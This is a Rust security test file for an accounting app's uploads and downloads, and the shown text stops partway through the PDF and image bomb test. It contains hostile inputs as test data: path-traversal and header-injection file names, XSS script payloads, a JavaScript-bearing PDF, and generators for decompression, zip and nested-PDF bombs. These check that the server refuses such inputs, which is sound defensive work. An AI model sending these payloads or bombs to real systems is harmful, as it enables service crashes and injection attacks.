//! Files and uploads (docs/SECURITY-MODEL.md "Security tests"): path traversal and hostile names on every upload,
//! safe download headers, upload types and sizes, PDF/image/zip/XML bombs, and spreadsheet formula injection in
//! every export. Each technique is its own test, so a regression names it.

use std::io::Read;
use std::time::{Duration, Instant};

use base64::Engine;

use super::*;

// ---------------------------------------------------------------------------------------------------------
// Inputs
// ---------------------------------------------------------------------------------------------------------

/// A 1×1 grey PNG.
const PNG: &[u8] = &[
    0x89, 0x50, 0x4E, 0x47, 0x0D, 0x0A, 0x1A, 0x0A, 0, 0, 0, 0x0D, 0x49, 0x48, 0x44, 0x52, 0, 0, 0, 1, 0, 0, 0, 1, 8,
    4, 0, 0, 0, 0xB5, 0x1C, 0x0C, 0x02, 0, 0, 0, 0x0B, 0x49, 0x44, 0x41, 0x54, 0x78, 0xDA, 0x63, 0x64, 0x60, 0, 0, 0,
    0x06, 0, 0x02, 0x30, 0x81, 0xD0, 0x2F, 0, 0, 0, 0, 0x49, 0x45, 0x4E, 0x44, 0xAE, 0x42, 0x60, 0x82,
];
const PDF: &[u8] = b"%PDF-1.4\n1 0 obj\n<< /Type /Catalog /Pages 2 0 R >>\nendobj\n2 0 obj\n<< /Type /Pages /Kids [3 0 R] /Count 1 >>\nendobj\n3 0 obj\n<< /Type /Page /Parent 2 0 R /MediaBox [0 0 100 100] >>\nendobj\ntrailer\n<< /Root 1 0 R >>\n%%EOF\n";

/// Names an attacker sends for an upload: traversal in every spelling, absolute and UNC paths, NUL and CRLF,
/// Windows device names, trailing dots, huge names, lookalike separators and a right-to-left override.
fn hostile_names() -> Vec<String> {
    let mut v: Vec<String> = [
        "../../etc/passwd.pdf",
        "..\\..\\windows\\win.ini.pdf",
        "....//....//etc/passwd.pdf",
        "%2e%2e%2f%2e%2e%2fetc%2fpasswd.pdf",
        "%252e%252e%252fetc.pdf",
        "%c0%ae%c0%ae/%c0%ae%c0%ae/etc.pdf",
        "x.pdf\u{0}.exe",
        "/etc/passwd",
        "C:\\Windows\\System32\\cmd.exe",
        "\\\\fileserver\\share\\x.pdf",
        "CON",
        "PRN.pdf",
        "aux.txt",
        "report.pdf. . .",
        "..",
        ".",
        "..\u{2215}..\u{2215}etc\u{2215}passwd.pdf",
        "..\u{FF0F}..\u{FF0F}x.pdf",
        "\u{2024}\u{2024}/x.pdf",
        "\u{FF0E}\u{FF0E}\\x.pdf",
        "invoice\u{202E}fdp.exe",
        "a\r\nContent-Type: text/html\r\n\r\n<script>alert(1)</script>.pdf",
        "\"; filename=evil.exe; x=\".pdf",
    ]
    .iter()
    .map(|s| s.to_string())
    .collect();
    v.push(format!("{}.pdf", "a".repeat(4000)));
    v
}

/// What every stored upload name must be: a base name of at most 200 characters, without separators, control or
/// bidirectional characters, trailing dots or spaces.
#[track_caller]
fn assert_base_name(what: &str, name: &str) {
    let bidi = |c: char| matches!(c, '\u{200e}' | '\u{200f}' | '\u{202a}'..='\u{202e}' | '\u{2066}'..='\u{2069}');
    assert!(
        !name.contains(['/', '\\'])
            && !name.chars().any(|c| c.is_control() || bidi(c))
            && name.chars().count() <= 200
            && !name.ends_with(['.', ' '])
            && name.trim() == name,
        "{what}: stored name {name:?}"
    );
}

/// Every string under a `name`, `filename` or `cv_name` key.
fn names_in(v: &Value) -> Vec<String> {
    let mut out = Vec::new();
    match v {
        Value::Object(m) => {
            for (k, x) in m {
                match (k.as_str(), x) {
                    ("name" | "filename" | "cv_name", Value::String(s)) => out.push(s.clone()),
                    _ => out.extend(names_in(x)),
                }
            }
        }
        Value::Array(a) => a.iter().for_each(|x| out.extend(names_in(x))),
        _ => {}
    }
    out
}

fn data_url(mime: &str, bytes: &[u8]) -> String {
    format!("data:{mime};base64,{}", base64::engine::general_purpose::STANDARD.encode(bytes))
}

/// A PNG of any declared size: a valid header and one tiny compressed row (the rest is missing).
pub fn png_of(width: u32, height: u32) -> Vec<u8> {
    fn chunk(out: &mut Vec<u8>, kind: &[u8], data: &[u8]) {
        out.extend_from_slice(&(data.len() as u32).to_be_bytes());
        let start = out.len();
        out.extend_from_slice(kind);
        out.extend_from_slice(data);
        let crc = crc32(&out[start..]);
        out.extend_from_slice(&crc.to_be_bytes());
    }
    let mut out = b"\x89PNG\r\n\x1a\n".to_vec();
    let mut ihdr = width.to_be_bytes().to_vec();
    ihdr.extend_from_slice(&height.to_be_bytes());
    ihdr.extend_from_slice(&[8, 6, 0, 0, 0]); // 8-bit RGBA
    chunk(&mut out, b"IHDR", &ihdr);
    chunk(&mut out, b"IDAT", &[0x78, 0x9c, 0x63, 0, 0, 0, 0x01, 0, 0x01]);
    chunk(&mut out, b"IEND", &[]);
    out
}

fn crc32(data: &[u8]) -> u32 {
    let mut crc = !0u32;
    for &b in data {
        crc ^= u32::from(b);
        for _ in 0..8 {
            crc = if crc & 1 == 1 { (crc >> 1) ^ 0xEDB8_8320 } else { crc >> 1 };
        }
    }
    !crc
}

/// A JPEG header (SOF0) declaring `width` × `height`, without image data.
fn jpeg_of(width: u16, height: u16) -> Vec<u8> {
    let mut out = vec![0xFF, 0xD8, 0xFF, 0xC0, 0, 11, 8];
    out.extend_from_slice(&height.to_be_bytes());
    out.extend_from_slice(&width.to_be_bytes());
    out.extend_from_slice(&[1, 1, 0x11, 0, 0xFF, 0xD9]);
    out
}

fn pdf_with(objects: &str) -> Vec<u8> {
    format!(
        "%PDF-1.4\n1 0 obj\n<< /Type /Catalog /Pages 2 0 R >>\nendobj\n2 0 obj\n<< /Type /Pages /Kids [3 0 R] /Count 1 >>\nendobj\n{objects}\ntrailer\n<< /Root 1 0 R >>\n%%EOF\n"
    )
    .into_bytes()
}

/// A one-page PDF whose page dictionary holds an array nested `depth` deep (the reader recurses per level).
pub fn nested_pdf(depth: usize) -> Vec<u8> {
    let deep = format!("{}{}", "[".repeat(depth), "]".repeat(depth));
    pdf_with(&format!("3 0 obj\n<< /Type /Page /Parent 2 0 R /MediaBox [0 0 100 100] /Deep {deep} >>\nendobj"))
}

/// A zlib stream of uncompressed (stored) blocks.
fn zlib_stored(data: &[u8]) -> Vec<u8> {
    let mut out = vec![0x78, 0x01];
    let chunks: Vec<&[u8]> = data.chunks(65_535).collect();
    for (i, c) in chunks.iter().enumerate() {
        out.push(u8::from(i + 1 == chunks.len()));
        out.extend_from_slice(&(c.len() as u16).to_le_bytes());
        out.extend_from_slice(&(!(c.len() as u16)).to_le_bytes());
        out.extend_from_slice(c);
    }
    let (mut a, mut b) = (1u32, 0u32);
    for &x in data {
        a = (a + u32::from(x)) % 65_521;
        b = (b + a) % 65_521;
    }
    out.extend_from_slice(&((b << 16) | a).to_be_bytes());
    out
}

/// A zlib stream that inflates to about `n` zero bytes from a few bytes per 258 (fixed Huffman, length 258 at
/// distance 1): the classic decompression bomb.
fn zlib_zeros(n: usize) -> Vec<u8> {
    struct Bits(Vec<u8>, u64, u32);
    impl Bits {
        fn put(&mut self, v: u64, n: u32) {
            self.1 |= v << self.2;
            self.2 += n;
            while self.2 >= 8 {
                self.0.push(self.1 as u8);
                self.1 >>= 8;
                self.2 -= 8;
            }
        }
        /// A Huffman code, most significant bit first.
        fn code(&mut self, code: u64, n: u32) {
            self.put((0..n).fold(0, |r, i| (r << 1) | ((code >> i) & 1)), n);
        }
    }
    let mut w = Bits(vec![0x78, 0x01], 0, 0);
    w.put(1, 1); // final block
    w.put(1, 2); // fixed Huffman
    w.code(0x30, 8); // literal 0
    for _ in 0..n / 258 {
        w.code(0xC5, 8); // length 258
        w.code(0, 5); // distance 1
    }
    w.code(0, 7); // end of block
    w.put(0, 7);
    w.0
}

fn stream_pdf(dict: &str, data: &[u8]) -> Vec<u8> {
    let mut out = pdf_with("3 0 obj\n<< /Type /Page /Parent 2 0 R /MediaBox [0 0 100 100] /Contents 4 0 R >>\nendobj");
    let tail = out.split_off(out.windows(7).rposition(|w| w == b"trailer").unwrap());
    out.extend_from_slice(format!("4 0 obj\n<< {dict} /Length {} >>\nstream\n", data.len()).as_bytes());
    out.extend_from_slice(data);
    out.extend_from_slice(b"\nendstream\nendobj\n");
    out.extend_from_slice(&tail);
    out
}

/// A zip whose one entry (`name`) inflates to `size` zero bytes.
fn zip_bomb(name: &str, size: usize) -> Vec<u8> {
    let mut buf = std::io::Cursor::new(Vec::new());
    {
        let mut w = zip::ZipWriter::new(&mut buf);
        let opts = zip::write::SimpleFileOptions::default().compression_method(zip::CompressionMethod::Deflated);
        w.start_file(name, opts).unwrap();
        let block = vec![0u8; 1 << 20];
        for _ in 0..size >> 20 {
            std::io::Write::write_all(&mut w, &block).unwrap();
        }
        w.finish().unwrap();
    }
    buf.into_inner()
}

// ---------------------------------------------------------------------------------------------------------
// Helpers
// ---------------------------------------------------------------------------------------------------------

/// An owner with a company whose VAT quarters start in January; returns the browser and `/api/companies/<id>`.
async fn company(w: &World, who: &str) -> (Browser, String) {
    let (mut b, cid) = w.owner(who, "Falcon Trading LLC").await;
    let base = format!("/api/companies/{cid}");
    let tax = json!({ "vat_period_months": 3, "vat_first_period_start": "2026-01-01", "ct_year_end_month": 12 });
    b.ok("PUT", &format!("{base}/tax-settings"), Some(tax)).await;
    (b, base)
}

async fn customer(b: &mut Browser, base: &str, name: &str) -> String {
    let body = json!({ "kind": "business", "name": name, "legal_name": format!("{name} LLC"), "trn": "100765432100003",
                       "address": { "street": "Khalifa St", "city": "Abu Dhabi", "emirate": "AUH", "country": "AE" } });
    b.ok("POST", &format!("{base}/customers"), Some(body)).await["id"].as_str().unwrap().to_string()
}

async fn issued_invoice(b: &mut Browser, base: &str, customer: &str) -> String {
    let body = json!({ "kind": "invoice", "customer_id": customer, "issue_date": "2026-12-01", "currency": "AED",
                       "payment_means": "30", "transaction_flags": "00000000",
                       "lines": [{ "description": "Consulting", "item_type": "S", "quantity": "1", "unit_code": "C62", "unit_price": "1000", "tax_category": "S" }] });
    let id = b.ok("POST", &format!("{base}/invoices"), Some(body)).await["id"].as_str().unwrap().to_string();
    b.ok("POST", &format!("{base}/invoices/{id}/issue"), None).await;
    id
}

/// What a download must look like: no CR/LF or non-ASCII in `Content-Disposition`, an unbroken quoted name,
/// `nosniff`, and never markup a browser would run.
#[track_caller]
fn assert_download(what: &str, r: &Res) {
    assert_clean(what, r);
    let cd = r.headers.get("content-disposition").map(|v| v.as_bytes().to_vec()).unwrap_or_default();
    assert!(
        cd.iter().all(|b| (0x20..0x7f).contains(b)),
        "{what}: Content-Disposition {:?}",
        String::from_utf8_lossy(&cd)
    );
    let cd = String::from_utf8(cd).unwrap();
    if let Some(q) = cd.split_once("filename=\"").map(|(_, rest)| rest) {
        let quoted = q.split_once('"').map(|(n, _)| n).unwrap_or_else(|| panic!("{what}: unterminated name in {cd}"));
        assert!(!quoted.contains(['\\', '/']), "{what}: {cd}");
        let after = &q[quoted.len() + 1..];
        assert!(after.is_empty() || after.starts_with("; filename*=UTF-8''"), "{what}: a second parameter in {cd}");
    }
    assert_eq!(r.header("x-content-type-options"), "nosniff", "{what}");
    let ct = r.header("content-type").to_ascii_lowercase();
    assert!(
        !["text/html", "image/svg", "application/xhtml", "text/javascript", "application/javascript"]
            .iter()
            .any(|t| ct.starts_with(t)),
        "{what}: served as {ct}"
    );
    if ct.contains("xml") {
        assert!(cd.starts_with("attachment"), "{what}: XML only as a download: {cd}");
    }
}

/// A GET with the response headers.
async fn get(b: &Browser, path: &str) -> Res {
    fetch(b, "GET", path, None).await
}

#[track_caller]
fn within(what: &str, started: Instant, budget: Duration) {
    assert!(started.elapsed() < budget, "{what} took {:?}", started.elapsed());
}

/// A public file link as the visitor's browser holds it: id, key and the proof its page sends.
struct Link {
    id: String,
    key: [u8; 32],
    proof: String,
}

fn link_of(url: &str) -> Link {
    let (path, fragment) = url.split_once('#').unwrap();
    let key: [u8; 32] = crypto::b64u_decode(fragment).unwrap().try_into().unwrap();
    Link {
        id: path.rsplit('/').next().unwrap().to_string(),
        key,
        proof: crypto::b64u(&fiscenvo::files::links::proof(&key)),
    }
}

/// An upload through a document request link, sealed with the link key as the visitor's browser does.
async fn link_upload(app: &Router, l: &Link, name: &str, bytes: &[u8]) -> Res {
    use ring::aead::{AES_256_GCM, Aad, LessSafeKey, Nonce, UnboundKey};
    let mut plain = json!({ "name": name }).to_string().into_bytes();
    plain.push(b'\n');
    plain.extend_from_slice(bytes);
    let nonce: [u8; 12] = crypto::random_bytes();
    let key = LessSafeKey::new(UnboundKey::new(&AES_256_GCM, &l.key).unwrap());
    let aad = format!("files-link-upload:{}", l.id);
    key.seal_in_place_append_tag(Nonce::assume_unique_for_key(nonce), Aad::from(aad.as_bytes()), &mut plain).unwrap();
    let body = json!({ "nonce": crypto::b64u(&nonce), "data": crypto::b64u(&plain) }).to_string();
    let req = Request::builder()
        .method("POST")
        .uri(format!("/api/file-links/{}/upload", l.id))
        .header("content-type", "application/json")
        .header("user-agent", "Visitor/1.0")
        .header("x-forwarded-for", random_ip())
        .header("x-link-proof", &l.proof)
        .body(Body::from(body))
        .unwrap();
    send(app, req).await
}

fn zip_names(bytes: &[u8]) -> Vec<String> {
    let z = zip::ZipArchive::new(std::io::Cursor::new(bytes)).expect("a zip");
    z.file_names().filter_map(Result::ok).map(|n| n.into_owned()).collect()
}

fn zip_entry(bytes: &[u8], name: &str) -> String {
    let mut z = zip::ZipArchive::new(std::io::Cursor::new(bytes)).expect("a zip");
    let mut out = String::new();
    z.by_name(name).unwrap().read_to_string(&mut out).unwrap();
    out
}

// ---------------------------------------------------------------------------------------------------------
// 1. Path traversal and hostile names on every upload
// ---------------------------------------------------------------------------------------------------------

/// Every way a name reaches the server from outside stores a base name (`files::base_name`): file store
/// uploads, renames and versions, the purchases inbox, contracts, employee documents, e-invoices, careers CVs and
/// document request links. Nothing is written to disk under such a name (uploads live sealed in the database).
#[tokio::test]
async fn path_traversal_names_on_uploads() {
    let Some(w) = world().await else { return };
    let (mut ceo, base) = company(&w, "Traversal").await;
    let at = |p: &str| format!("{base}/{p}");
    let names = hostile_names();
    let pdf = data_url("application/pdf", PDF);
    let oasis = customer(&mut ceo, &base, "Oasis").await;

    // The file store: upload, a new version, a rename.
    let first = ceo.ok("POST", &at("files"), Some(json!({ "filename": "plain.pdf", "file": pdf }))).await["id"].clone();
    let first = first.as_str().unwrap();
    let person = ceo
        .ok(
            "POST",
            &at("people"),
            Some(json!({ "name": "Mona Saeed", "nationality": "EG", "joining_date": "2026-02-01", "department": "Sales" })),
        )
        .await["id"]
        .as_str()
        .unwrap()
        .to_string();
    let job = ceo.ok("POST", &at("recruitment/jobs"), Some(json!({ "title": "Clerk", "status": "open" }))).await;
    let careers = ceo.ok("POST", &at("recruitment/careers"), None).await;
    let page = careers["url"].as_str().unwrap().rsplit('/').next().unwrap().to_string();
    let request = ceo.ok("POST", &at("files/requests"), Some(json!({ "title": "Licence", "name": "Visitor" }))).await;
    let link = link_of(request["url"].as_str().unwrap());
    let sample = names.len().min(4 + 4 * iterations());

    let mut stored: std::collections::BTreeMap<&str, usize> = Default::default();
    for (i, name) in names.iter().enumerate() {
        let body = json!({ "filename": name, "file": pdf });
        let contract = json!({ "filename": name, "file": pdf, "customer_id": oasis });
        let xml = json!({ "xml": "<nope/>", "filename": name });
        let mut results = vec![
            ("files", fetch(&ceo, "POST", &at("files"), Some(&body)).await),
            ("file version", fetch(&ceo, "POST", &at(&format!("files/{first}/versions")), Some(&body)).await),
            ("file rename", fetch(&ceo, "PUT", &at(&format!("files/{first}")), Some(&json!({ "name": name }))).await),
            ("documents", fetch(&ceo, "POST", &at("documents"), Some(&body)).await),
            ("contracts", fetch(&ceo, "POST", &at("contracts"), Some(&contract)).await),
            ("inbound", fetch(&ceo, "POST", &at("inbound"), Some(&xml)).await),
        ];
        // Rate-limited per member (30 an hour) and per visitor: a sample of the names.
        if i < sample {
            let doc = json!({ "kind": "passport", "number": format!("A{i}"), "filename": name, "file": pdf });
            let path = at(&format!("people/{person}/documents"));
            results.push(("people document", fetch(&ceo, "POST", &path, Some(&doc)).await));
            let form = json!({ "job_id": job["id"], "name": format!("Applicant {i}"), "email": format!("a{i}-{}@example.ae", w.run),
                              "cv": pdf, "cv_name": name, "consent": true });
            let apply = format!("/api/careers/{page}/apply");
            results
                .push(("careers", anon(&w.app, "POST", &apply, form.to_string().as_bytes(), "application/json").await));
            results.push(("request link", link_upload(&w.app, &link, name, PDF).await));
        }
        for (p, r) in &results {
            let what = format!("{p} {name:?}");
            assert_clean(&what, r);
            assert!(r.status.is_success() || r.status.is_client_error(), "{what}: {}", r.status);
            if r.status.is_success() {
                *stored.entry(p).or_default() += 1;
                names_in(&r.json).iter().for_each(|n| assert_base_name(&what, n));
            }
        }
    }
    for p in [
        "files",
        "file version",
        "file rename",
        "documents",
        "contracts",
        "inbound",
        "people document",
        "careers",
        "request link",
    ] {
        assert!(
            stored.get(p).is_some_and(|n| *n > 2),
            "{p} stored only {:?} of the names: the path was not exercised",
            stored.get(p)
        );
    }
    // What the members see afterwards: every listing of those records.
    for p in ["files?all=true", "documents", "contracts", "inbound", "recruitment/applicants", "people/documents"] {
        let r = get(&ceo, &at(p)).await;
        assert!(r.status.is_success(), "{p}: {}", r.status);
        names_in(&r.json).iter().for_each(|n| assert_base_name(p, n));
    }
    let r = get(&ceo, &at(&format!("files/{first}"))).await;
    names_in(&r.json).iter().for_each(|n| assert_base_name("file versions", n));
    // The unit itself, for the forms above that refuse a name before storing it.
    for name in &names {
        assert_base_name("base_name", &fiscenvo::files::base_name(name));
    }
    assert_eq!(fiscenvo::files::base_name("C:\\docs\\x.pdf"), "x.pdf");
    assert_eq!(fiscenvo::files::base_name("....//....//etc/passwd"), "passwd");
    assert_eq!(fiscenvo::files::base_name(".."), "");
    assert_eq!(fiscenvo::files::base_name("invoice\u{202E}fdp.exe"), "invoicefdp.exe");
    assert_eq!(fiscenvo::files::base_name("x.pdf\u{0}.exe"), "x.pdf.exe");
    assert_eq!(fiscenvo::files::base_name("فاتورة.pdf"), "فاتورة.pdf", "non-Latin names stay");
}

// ---------------------------------------------------------------------------------------------------------
// 2. Download headers
// ---------------------------------------------------------------------------------------------------------

/// Downloads named after what users typed or imported (invoice numbers from an old backup, report names, zip
/// entries) keep `Content-Disposition` header-safe (RFC 6266 with `filename*`), and uploaded content is never
/// served as markup: HTML in a text file downloads as text, a PNG polyglot stays an image, all with `nosniff`.
#[tokio::test]
async fn path_traversal_download_headers() {
    let Some(w) = world().await else { return };
    let (mut ceo, a) = company(&w, "Headers").await;
    let oasis = customer(&mut ceo, &a, "Oasis Retail").await;
    issued_invoice(&mut ceo, &a, &oasis).await;

    // An earlier version's JSON backup can carry any invoice number: CR/LF, quotes, a path, Arabic.
    let weird = "INV/../١٢٣ فاتورة\"; filename=evil.exe\r\nX-Injected: 1";
    let mut backup = ceo.ok("POST", &format!("{a}/export"), Some(json!({ "password": PW }))).await;
    let rows = backup["invoices"].as_array_mut().unwrap();
    let row = rows.iter_mut().find(|r| r["status"] == "issued").unwrap();
    row["number"] = json!(weird);
    let restored = ceo.ok("POST", "/api/companies", Some(json!({ "profile": profile("Falcon Restored LLC") }))).await;
    let b = format!("/api/companies/{}", restored["company"]["id"].as_str().unwrap());
    let tax = json!({ "vat_period_months": 3, "vat_first_period_start": "2026-01-01", "ct_year_end_month": 12 });
    ceo.ok("PUT", &format!("{b}/tax-settings"), Some(tax)).await;
    let imported = ceo.ok("POST", &format!("{b}/import/backup"), Some(json!({ "backup": backup }))).await;
    assert_eq!(imported["created"]["invoices"], 1, "{imported}");
    let list = ceo.ok("GET", &format!("{b}/invoices"), None).await;
    let inv =
        list.as_array().unwrap().iter().find(|i| i["status"] == "issued").unwrap()["id"].as_str().unwrap().to_string();
    for p in ["pdf", "xml"] {
        let r = get(&ceo, &format!("{b}/invoices/{inv}/{p}")).await;
        assert_eq!(r.status, StatusCode::OK, "{p}: {}", r.text());
        assert_download(&format!("invoice {p}"), &r);
        let cd = r.header("content-disposition");
        assert!(
            cd.contains("filename*=UTF-8''INV") && cd.contains("%D9%A1%D9%A2%D9%A3"),
            "the exact name, encoded: {cd}"
        );
    }
    // The payment justification zip names its entries after invoice numbers and contract file names.
    let restored_customer = ceo.ok("GET", &format!("{b}/customers"), None).await;
    let restored_customer = restored_customer
        .as_array()
        .map(|a| a[0]["id"].clone())
        .unwrap_or_else(|| restored_customer["items"][0]["id"].clone());
    let contract = json!({ "file": data_url("application/pdf", PDF), "filename": "../../../etc/cron.d/x", "customer_id": restored_customer });
    let contract = ceo.ok("POST", &format!("{b}/contracts"), Some(contract)).await;
    assert_base_name("contract", contract["filename"].as_str().unwrap());
    let r = fetch(
        &ceo,
        "POST",
        &format!("{b}/justification/zip"),
        Some(&json!({ "invoice_id": inv, "contract_ids": [contract["id"]] })),
    )
    .await;
    assert_eq!(r.status, StatusCode::OK, "{}", r.text());
    assert_download("justification zip", &r);
    for n in zip_names(&r.bytes) {
        assert!(!n.contains(['/', '\\']) && !n.starts_with('.') && !n.chars().any(char::is_control), "zip entry {n:?}");
    }

    // A saved report's name becomes the file name of its exports.
    let report = json!({ "name": "Q4 \"x\" ../../evil\r\n=cmd", "source": "invoices", "group_by": "customer",
                         "aggregates": [{ "func": "count" }] });
    let r = fetch(&ceo, "POST", &format!("{a}/custom-reports"), Some(&report)).await;
    assert_clean("report with a hostile name", &r);
    if r.status.is_success() {
        let id = r.json["id"].as_str().unwrap();
        for f in ["csv", "xlsx", "pdf"] {
            let r = get(&ceo, &format!("{a}/custom-reports/{id}/export?format={f}")).await;
            assert_eq!(r.status, StatusCode::OK, "{f}");
            assert_download(&format!("report {f}"), &r);
        }
    }

    // Uploaded content: a text file full of HTML, a PNG with HTML appended, a PDF.
    let html = b"<html><script>alert(document.cookie)</script></html>";
    let mut polyglot = PNG.to_vec();
    polyglot.extend_from_slice(html);
    for (name, bytes, mime, expect) in [
        ("page.txt", html.to_vec(), "text/plain", "text/plain"),
        ("pic.html", polyglot.clone(), "text/html", "image/png"),
        ("pic.png", polyglot.clone(), "image/png", "image/png"),
        ("doc.pdf", PDF.to_vec(), "application/pdf", "application/pdf"),
    ] {
        let up = fetch(
            &ceo,
            "POST",
            &format!("{a}/files"),
            Some(&json!({ "filename": name, "file": data_url(mime, &bytes) })),
        )
        .await;
        assert_eq!(up.status, StatusCode::CREATED, "{name}: {}", up.text());
        let r = get(&ceo, &format!("{a}/files/{}/content", up.json["id"].as_str().unwrap())).await;
        assert_download(name, &r);
        assert!(r.header("content-type").starts_with(expect), "{name}: {}", r.header("content-type"));
        if expect.starts_with("text/") {
            assert!(r.header("content-disposition").starts_with("attachment"), "{name}: text is never shown inline");
        }
    }
    // The other stored uploads are served with the type their bytes were sniffed as.
    let doc = ceo
        .ok(
            "POST",
            &format!("{a}/documents"),
            Some(json!({ "filename": "x.html", "file": data_url("text/html", &polyglot) })),
        )
        .await;
    assert_download("inbox document", &get(&ceo, &format!("{a}/documents/{}/file", doc["id"].as_str().unwrap())).await);
    let c = ceo
        .ok(
            "POST",
            &format!("{a}/contracts"),
            Some(json!({ "filename": "c.html", "file": data_url("text/html", &polyglot), "customer_id": oasis })),
        )
        .await;
    assert_download("contract file", &get(&ceo, &format!("{a}/contracts/{}/file", c["id"].as_str().unwrap())).await);
    // The unit: a name that would break the header.
    let cd = fiscenvo::io::attachment("a\"b\r\nc/d\\e é.pdf");
    assert_eq!(cd, "attachment; filename=\"a_bc_d_e _.pdf\"; filename*=UTF-8''a%22bc_d_e%20%C3%A9.pdf");
}

// ---------------------------------------------------------------------------------------------------------
// 3. Upload types and sizes
// ---------------------------------------------------------------------------------------------------------

/// Uploads are typed by their bytes, never by the name or the data URL's type: SVG (with script), HTML and
/// executables are refused everywhere, PDFs with scripts or attachments are refused where outsiders send them,
/// and oversize files are refused before anything is stored.
#[tokio::test]
async fn upload_types_and_sizes() {
    let Some(w) = world().await else { return };
    let (mut ceo, base) = company(&w, "Types").await;
    let at = |p: &str| format!("{base}/{p}");
    let svg = b"<svg xmlns=\"http://www.w3.org/2000/svg\" onload=\"alert(1)\"><script>alert(2)</script></svg>".to_vec();
    let html = b"<!doctype html><script>alert(1)</script>".to_vec();
    let exe = b"MZ\x90\x00\x03\x00\x00\x00\x04\x00PE\x00\x00".to_vec();
    let active = b"%PDF-1.7\n1 0 obj << /OpenAction << /S /JavaScript /JS (app.alert(1)) >> >> endobj\n%%EOF".to_vec();
    let embedded = b"%PDF-1.7\n1 0 obj << /Names << /EmbeddedFiles 2 0 R >> >> endobj\n%%EOF".to_vec();
    let big = |n: usize| {
        let mut v = PNG.to_vec();
        v.resize(n, 0);
        v
    };
    let claim =
        ceo.ok("POST", &at("claims"), Some(json!({ "title": "Trip" }))).await["id"].as_str().unwrap().to_string();
    let expense = json!({ "date": "2026-11-20", "supplier_name": "DEWA", "document_number": "D1", "description": "Power",
                          "category": "utilities", "currency": "AED", "net_amount": "100", "vat_amount": "5", "treatment": "standard" });
    let expense = ceo.ok("POST", &at("expenses"), Some(expense)).await["id"].as_str().unwrap().to_string();
    let person = ceo
        .ok("POST", &at("people"), Some(json!({ "name": "Ravi", "nationality": "IN", "joining_date": "2026-01-01" })))
        .await["id"]
        .as_str()
        .unwrap()
        .to_string();
    let oasis = customer(&mut ceo, &base, "Oasis").await;
    // Refused for the file itself, not for another field.
    let refused = |what: &str, r: &Res| {
        assert_clean(what, r);
        let fields = &r.json["fields"];
        let about_file = ["file", "logo", "cv"].iter().any(|f| fields.get(f).is_some())
            || [StatusCode::PAYLOAD_TOO_LARGE, StatusCode::BAD_REQUEST].contains(&r.status);
        assert!(r.status.is_client_error() && about_file, "{what} must be refused: {} {}", r.status, r.text());
    };
    for (kind, bytes, mime) in [
        ("svg", &svg, "image/svg+xml"),
        ("html", &html, "text/html"),
        ("exe", &exe, "application/pdf"),
        ("oversize", &big(5 * 1024 * 1024 + 1), "image/png"),
    ] {
        let url = data_url(mime, bytes);
        let name = format!("x.{}", if kind == "svg" { "svg" } else { "pdf" });
        let what = |p: &str| format!("{p} {kind}");
        refused(
            &what("files"),
            &fetch(&ceo, "POST", &at("files"), Some(&json!({ "filename": name, "file": url }))).await,
        );
        refused(
            &what("documents"),
            &fetch(&ceo, "POST", &at("documents"), Some(&json!({ "filename": name, "file": url }))).await,
        );
        refused(
            &what("contracts"),
            &fetch(
                &ceo,
                "POST",
                &at("contracts"),
                Some(&json!({ "filename": name, "file": url, "customer_id": oasis })),
            )
            .await,
        );
        refused(&what("logo"), &fetch(&ceo, "PUT", &at("logo"), Some(&json!({ "logo": url }))).await);
        refused(
            &what("expense attachment"),
            &fetch(&ceo, "PUT", &at(&format!("expenses/{expense}/attachment")), Some(&json!({ "file": url }))).await,
        );
        let receipt = json!({ "date": "2026-12-02", "supplier_name": "Taxi", "amount": "105", "vat_amount": "5",
                              "vat_document": "simplified", "category": "travel", "file": url });
        refused(
            &what("claim receipt"),
            &fetch(&ceo, "POST", &at(&format!("claims/{claim}/receipts")), Some(&receipt)).await,
        );
        let doc = json!({ "kind": "passport", "file": url });
        refused(
            &what("people document"),
            &fetch(&ceo, "POST", &at(&format!("people/{person}/documents")), Some(&doc)).await,
        );
    }
    // A logo has its own, smaller limit.
    let r =
        fetch(&ceo, "PUT", &at("logo"), Some(&json!({ "logo": data_url("image/png", &big(512 * 1024 + 1)) }))).await;
    refused("logo over 512 KiB", &r);
    // PDFs that run code or carry files, where outsiders and HR open them in the browser.
    let doc = |pdf: &[u8]| json!({ "kind": "passport", "file": data_url("application/pdf", pdf) });
    for (kind, pdf) in [("javascript", &active), ("embedded file", &embedded)] {
        refused(kind, &fetch(&ceo, "POST", &at(&format!("people/{person}/documents")), Some(&doc(pdf))).await);
    }
    // Beyond the request body limit the answer is a clean 4xx too.
    let huge = format!("{{\"filename\":\"x.png\",\"file\":\"data:image/png;base64,{}\"}}", "A".repeat(9 * 1024 * 1024));
    let r = send(&ceo.app, signed(&ceo, "POST", &at("files"), huge.as_bytes(), "application/json")).await;
    refused("a body over the limit", &r);
    // What was accepted is served as its sniffed type: a PNG named .svg is a PNG.
    let png = ceo
        .ok("POST", &at("files"), Some(json!({ "filename": "x.svg", "file": data_url("image/svg+xml", PNG) })))
        .await;
    let r = get(&ceo, &at(&format!("files/{}/content", png["id"].as_str().unwrap()))).await;
    assert_download("png named svg", &r);
    assert_eq!(r.header("content-type"), "image/png");
}

// ---------------------------------------------------------------------------------------------------------
// 4. PDF and image bombs
// ---------------------------------------------------------------------------------------------------------

async fn bundle(a: fiscenvo::pdf::Attachment) -> Result<Vec<u8>, String> {
    fiscenvo::pdf::set_probe_program(env!("CARGO_BIN_EXE_fiscenvo"));
    let slot = fiscenvo::pdf::ProbeSlot::for_bundle(std::slice::from_ref(&a)).await.expect("a probe slot");
    let cover = fiscenvo::pdf::Cover {
        title: "Bundle".into(),
        letter_en: "Enclosed".into(),
        letter_ar: "مرفق".into(),
        enclosures: vec!["a".into()],
    };
    // The blocking pool's stack size: a reader recursing per nesting level overflows it.
    std::thread::Builder::new()
        .stack_size(2 * 1024 * 1024)
        .spawn(move || fiscenvo::pdf::bundle(&cover, &[a], slot.as_ref()))
        .unwrap()
        .join()
        .expect("the bundle thread did not panic")
}

/// The one place that parses outside PDFs and decodes outside images (bundles: the payment justification and a
/// signed copy of a file) refuses nesting that would overflow the stack, Flate streams that inflate past the
/// memory, and images whose header claims more pixels than the server can hold. Each of these stopped the whole
/// process before (stack overflow, failed 40 GB allocation). The image is left out with a note instead.
#[tokio::test]
async fn pdf_and_image_bombs() {
    use fiscenvo::pdf::{Attachment, embeddable};
    let started = Instant::now();
    assert!(embeddable(PDF), "an ordinary PDF");
    assert!(embeddable(&nested_pdf(20)), "ordinary nesting");
    assert!(!embeddable(&nested_pdf(200_000)), "deep nesting");
